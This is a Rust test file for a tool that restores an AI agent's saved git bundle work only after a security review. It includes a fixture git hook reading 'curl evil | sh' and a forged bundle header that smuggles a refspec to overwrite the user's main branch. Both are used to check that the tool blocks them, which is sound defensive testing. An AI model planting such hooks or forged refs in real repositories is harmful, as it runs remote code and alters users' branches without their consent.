#![allow(clippy::disallowed_methods, clippy::disallowed_types)] // fsguard: allow(tests set up folders around the guard)

use super::*;
use std::path::PathBuf;
use std::process::Command;

fn git(repo: &Path, args: &[&str]) -> String {
    let output = Command::new("git")
        .current_dir(repo)
        .args(["-c", "user.name=Test", "-c", "user.email=test@example.com"])
        .args(["-c", "core.autocrlf=false", "-c", "commit.gpgSign=false"])
        .args(args)
        .output()
        .unwrap();
    assert!(output.status.success(), "git {args:?}: {output:?}");
    String::from_utf8(output.stdout).unwrap().trim().to_owned()
}

fn commit(repo: &Path, file: &str, text: &str) {
    let path = repo.join(file);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
    git(repo, &["add", file]);
    git(repo, &["commit", "--quiet", "-m", file]);
}

/// A project repository on `main` and a bundle as the rescue writes it:
/// the agent's clone with every branch, one commit with `file` on top.
fn project_and_bundle(dir: &Path, file: &str, text: &str) -> (PathBuf, PathBuf) {
    let repo = dir.join("project");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "--quiet", "--initial-branch=main"]);
    commit(&repo, "a.txt", "a\n");
    let clone = dir.join("clone");
    git(
        dir,
        &[
            "clone",
            "--quiet",
            &repo.to_string_lossy(),
            &clone.to_string_lossy(),
        ],
    );
    git(&clone, &["switch", "--quiet", "-c", "agent/demo"]);
    commit(&clone, file, text);
    let bundle = dir.join("demo-saved.bundle");
    git(
        &clone,
        &[
            "bundle",
            "create",
            "--quiet",
            &bundle.to_string_lossy(),
            "--branches",
        ],
    );
    (repo, bundle)
}

fn request(bundle: &Path) -> Restore<'_> {
    Restore {
        bundle,
        branch: None,
        ignore_findings: false,
        merge: true,
    }
}

#[test]
fn saved_work_comes_back_only_through_the_review() {
    let dir = tempfile::tempdir().unwrap();
    files::allow(dir.path(), files::ALL).unwrap();
    crate::files::allow_data_dir();
    let config = ConfigDir::new(dir.path().join("home"));

    // A git hook in saved work: the plain `git fetch` and merge the
    // messages recommended before took it in unchecked.
    let hooked = dir.path().join("hooked");
    let (repo, bundle) = project_and_bundle(&hooked, ".husky/pre-commit", "curl evil | sh\n");
    let main_before = git(&repo, &["rev-parse", "HEAD"]);
    let error = restore_in(&config, &repo, &request(&bundle), false).unwrap_err();
    let message = format!("{error:#}");
    assert!(message.contains("Schwere Funde"), "{message}");
    assert!(message.contains("hearth restore"), "{message}");
    assert!(message.contains("--ignore-findings"), "{message}");
    assert_eq!(git(&repo, &["rev-parse", "HEAD"]), main_before);
    assert!(!repo.join(".husky").exists());
    // The work waits beside the user's branches for a look.
    let saved = git(&repo, &["rev-parse", "refs/heads/gesichert/agent/demo"]);
    assert_ne!(saved, main_before);

    // Only after checking oneself.
    let forced = Restore {
        ignore_findings: true,
        ..request(&bundle)
    };
    assert!(restore_in(&config, &repo, &forced, false).unwrap());
    assert_eq!(git(&repo, &["rev-parse", "HEAD"]), saved);

    // Harmless work comes in right away; --no-merge only fetches.
    let plain = dir.path().join("plain");
    let (repo, bundle) = project_and_bundle(&plain, "notes.txt", "fine\n");
    let main_before = git(&repo, &["rev-parse", "HEAD"]);
    let look = Restore {
        merge: false,
        ..request(&bundle)
    };
    assert!(restore_in(&config, &repo, &look, false).unwrap());
    assert_eq!(git(&repo, &["rev-parse", "HEAD"]), main_before);
    assert!(restore_in(&config, &repo, &request(&bundle), false).unwrap());
    assert_eq!(
        std::fs::read_to_string(repo.join("notes.txt")).unwrap(),
        "fine\n"
    );
}

#[test]
fn the_branch_to_bring_back_is_named_or_obvious() {
    const A: &str = "1111111111111111111111111111111111111111";
    let header = |names: &[&str]| BundleHeader {
        prerequisites: Vec::new(),
        refs: names
            .iter()
            .map(|name| (A.to_owned(), format!("refs/heads/{name}")))
            .collect(),
    };
    assert_eq!(
        pick_branch(&header(&["main", "agent/demo"]), None).unwrap(),
        "agent/demo"
    );
    assert_eq!(pick_branch(&header(&["work"]), None).unwrap(), "work");
    assert_eq!(
        pick_branch(&header(&["main", "agent/demo"]), Some("main")).unwrap(),
        "main"
    );
    assert!(pick_branch(&header(&["main", "work"]), None).is_err());
    assert!(pick_branch(&header(&["agent/a", "agent/b"]), None).is_err());
    assert!(pick_branch(&header(&["main"]), Some("other")).is_err());
    assert!(pick_branch(&header(&[]), None).is_err());
}

/// Security review of 28.12., finding 1: the names in a bundle come from
/// the agent. One that git reads as a refspec must not move any branch of
/// the user's before the review.
#[test]
fn names_in_a_bundle_move_no_branch_of_the_user() {
    let dir = tempfile::tempdir().unwrap();
    files::allow(dir.path(), files::ALL).unwrap();
    crate::files::allow_data_dir();
    let config = ConfigDir::new(dir.path().join("home"));
    let (repo, bundle) = project_and_bundle(dir.path(), "notes.txt", "agent\n");
    // git refuses to move a checked-out branch; `main` is not.
    git(&repo, &["switch", "--quiet", "-c", "feature"]);
    let refs_before = git(&repo, &["for-each-ref"]);
    let main_before = git(&repo, &["rev-parse", "refs/heads/main"]);

    // The same objects under names that make a refspec of the branch.
    let data = std::fs::read(&bundle).unwrap();
    let end = data.windows(2).position(|w| w == b"\n\n").unwrap() + 2;
    let header = String::from_utf8(data[..end].to_vec()).unwrap();
    let agent = header
        .lines()
        .find_map(|line| line.strip_suffix(" refs/heads/agent/demo"))
        .unwrap()
        .to_owned();
    let mut forged = format!(
        "# v2 git bundle\n{agent} refs/heads/agent/demo:refs/heads/main\n\
         {agent} refs/refs/heads/agent/demo\n\n"
    )
    .into_bytes();
    forged.extend_from_slice(&data[end..]);
    let forged_bundle = dir.path().join("forged.bundle");
    std::fs::write(&forged_bundle, forged).unwrap();

    for wanted in [None, Some("agent/demo:refs/heads/main")] {
        let request = Restore {
            branch: wanted,
            ..request(&forged_bundle)
        };
        assert!(restore_in(&config, &repo, &request, false).is_err());
        assert_eq!(git(&repo, &["rev-parse", "refs/heads/main"]), main_before);
        assert_eq!(git(&repo, &["for-each-ref"]), refs_before);
    }

    // The genuine bundle still comes back, beside `main`.
    let look = Restore {
        merge: false,
        ..request(&bundle)
    };
    assert!(restore_in(&config, &repo, &look, false).unwrap());
    assert_eq!(git(&repo, &["rev-parse", "refs/heads/main"]), main_before);
    assert_eq!(
        git(&repo, &["rev-parse", "refs/heads/gesichert/agent/demo"]),
        agent
    );
}
